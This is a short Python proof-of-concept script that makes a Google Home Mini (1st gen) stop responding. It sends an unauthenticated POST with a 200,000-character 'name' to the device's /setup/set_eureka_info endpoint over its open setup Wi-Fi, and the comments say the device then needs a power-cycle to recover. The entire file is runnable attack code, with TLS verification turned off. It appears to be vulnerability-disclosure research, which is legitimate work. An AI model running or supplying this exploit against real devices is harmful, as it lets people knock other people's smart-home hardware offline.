#!/usr/bin/env python3
# Proof-of-concept: unauthenticated pre-provisioning denial-of-service on a
# Google Home Mini (1st gen) via an oversized "name" in /setup/set_eureka_info.
#
# Effect: the request returns HTTP 200, then the device goes fully unreachable
# (setup AP + BLE drop) within seconds and does NOT self-recover. It is restored
# by a power-cycle. This is a DoS only -- no code execution.
#
# Prerequisite: be joined to the Mini's own OPEN setup Wi-Fi AP (device
# unprovisioned / in setup mode). No authentication is required.
#
# Usage: python3 poc.py [device-setup-ap-ip]   (default: 192.168.255.249,
#        the Mini's own setup-AP gateway address)
import sys, ssl, json, urllib.request

ip = sys.argv[1] if len(sys.argv) > 1 else "192.168.255.249"
url = "https://%s:8443/setup/set_eureka_info" % ip
body = json.dumps({"name": "A" * 200000}).encode()
ctx = ssl._create_unverified_context()  # device presents a self-signed setup cert

req = urllib.request.Request(url, data=body,
                             headers={"Content-Type": "application/json"},
                             method="POST")
try:
    r = urllib.request.urlopen(req, timeout=5, context=ctx)
    print("sent -> HTTP %s; device should become unreachable within seconds "
          "(power-cycle to recover)." % r.status)
except Exception as e:
    print("request error (device may already be down):", e)
